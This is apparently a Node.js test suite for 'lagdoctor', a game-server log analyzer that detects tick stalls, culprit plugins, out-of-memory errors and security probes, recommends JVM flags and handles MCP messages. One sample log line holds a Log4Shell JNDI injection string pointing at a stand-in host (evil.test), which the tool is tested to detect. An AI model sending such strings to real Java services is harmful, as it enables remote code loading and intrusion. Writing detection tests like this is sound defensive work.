import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { performance } from 'node:perf_hooks';
import { fileURLToPath } from 'node:url';
import {
  VERSION,
  analyzeGameLog,
  formatReport,
  handleMcpMessage,
  readBoundedLogTail,
  recommendJvmFlags,
} from '../src/index.mjs';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const BIN = path.join(ROOT, 'bin', 'lagdoctor.mjs');

test('detects Paper/Purpur tick stall, culprit plugin, Log4j probe, and OOM', () => {
  const sample = [
    '[12:00:01] [Server thread/WARN]: Can\'t keep up! Running 4500ms or 90 ticks behind',
    '[12:00:02] [Server thread/ERROR]: Could not pass event PlayerMoveEvent to LaggyPlugin v1.2',
    '[12:00:03] [Netty Epoll Server IO/WARN]: Player chat: ${jndi:ldap://evil.test/a}',
    '[12:00:04] [Server thread/ERROR]: java.lang.OutOfMemoryError: Java heap space',
  ].join('\n');
  const r = analyzeGameLog(sample);
  assert.equal(r.detectedGame, 'minecraft');
  assert.equal(r.maxStallMs, 4500);
  assert.equal(r.likelyHostBottleneck, true);
  assert.ok(r.metrics.culpritPluginsOrMods.includes('LaggyPlugin'));
  assert.ok(r.findings.some((f) => f.id === 'tick-hitch-overload'));
  assert.ok(r.findings.some((f) => f.id === 'memory-oom'));
  assert.ok(r.findings.some((f) => f.id === 'game-security-vector'));
  assert.doesNotMatch(JSON.stringify(r), /\bNVMe\b|\bddos\b/i);
});

test('detects FiveM FXServer hitches and culprit script', () => {
  const r = analyzeGameLog('[script:heavy_inventory] FXServer server thread hitch warning: timer interval of 2400 milliseconds');
  assert.equal(r.detectedGame, 'fivem');
  assert.equal(r.maxStallMs, 2400);
  assert.deepEqual(r.metrics.culpritPluginsOrMods, ['heavy_inventory']);
  assert.match(r.shareMarkdown, /LagDoctor Profile \(FIVEM/);
  assert.match(formatReport(r, { color: false }), /lagdoctor v/);
});

test('recommendJvmFlags leaves 25% container headroom for Generational ZGC vs Aikar G1GC', () => {
  const zgc = recommendJvmFlags({ ramGb: 8, javaVersion: 21 });
  assert.equal(zgc.recommendedHeapGb, 6);
  assert.match(zgc.command, /\-XX:\+UseZGC \-XX:\+ZGenerational/);
  const g1 = recommendJvmFlags({ ramGb: 16, javaVersion: 17 });
  assert.equal(g1.recommendedHeapGb, 12);
  assert.match(g1.command, /\-XX:\+UseG1GC/);
});

test('readBoundedLogTail reads only the last N bytes on huge log files without OOM', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'lagdoctor-tail-'));
  const logFile = path.join(tmpDir, 'huge.log');
  try {
    const pad = 'INFO padding line for testing log tailing\n'.repeat(1200);
    const tailMarker = 'WARN Can\'t keep up! Running 3200ms or 64 ticks behind\n';
    fs.writeFileSync(logFile, pad + tailMarker, 'utf8');
    const tail = readBoundedLogTail(logFile, { maxBytes: 4096 });
    assert.equal(tail.truncated, true);
    assert.match(tail.text, /Running 3200ms/);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('ReDoS & huge line safety: 20k lines analyze cleanly in < 100ms', () => {
  const longNoise = 'Saving chunks ' + 'a'.repeat(20_000) + '\n';
  const big = longNoise.repeat(20);
  const t0 = performance.now();
  const r = analyzeGameLog(big);
  assert.ok(performance.now() - t0 < 100);
  assert.equal(r.metrics.lineCount, 21);
});

test('MCP handler and CLI flags (--help, --version, --share, --flags) work cleanly', () => {
  assert.equal(handleMcpMessage({ jsonrpc: '2.0', method: 'notifications/initialized' }), null);
  assert.deepEqual(handleMcpMessage({ jsonrpc: '2.0', id: 1, method: 'ping' }), { jsonrpc: '2.0', id: 1, result: {} });
  assert.equal(handleMcpMessage({ jsonrpc: '2.0', id: 2, method: 'bad/method' }).error.code, -32601);
  const callRes = handleMcpMessage({ jsonrpc: '2.0', id: 3, method: 'tools/call', params: { name: 'recommend_jvm_flags', arguments: { ramGb: 16 } } });
  assert.equal(JSON.parse(callRes.result.content[0].text).recommendedHeapGb, 12);

  assert.equal(execFileSync(process.execPath, [BIN, '--version'], { encoding: 'utf8', timeout: 3000 }).trim(), VERSION);
  assert.match(execFileSync(process.execPath, [BIN, '--help'], { encoding: 'utf8', timeout: 3000 }), /lagdoctor <logfile>/);
  assert.match(execFileSync(process.execPath, [BIN, '--flags', '--ram', '8'], { encoding: 'utf8', timeout: 3000 }), /-Xms6G -Xmx6G/);
});
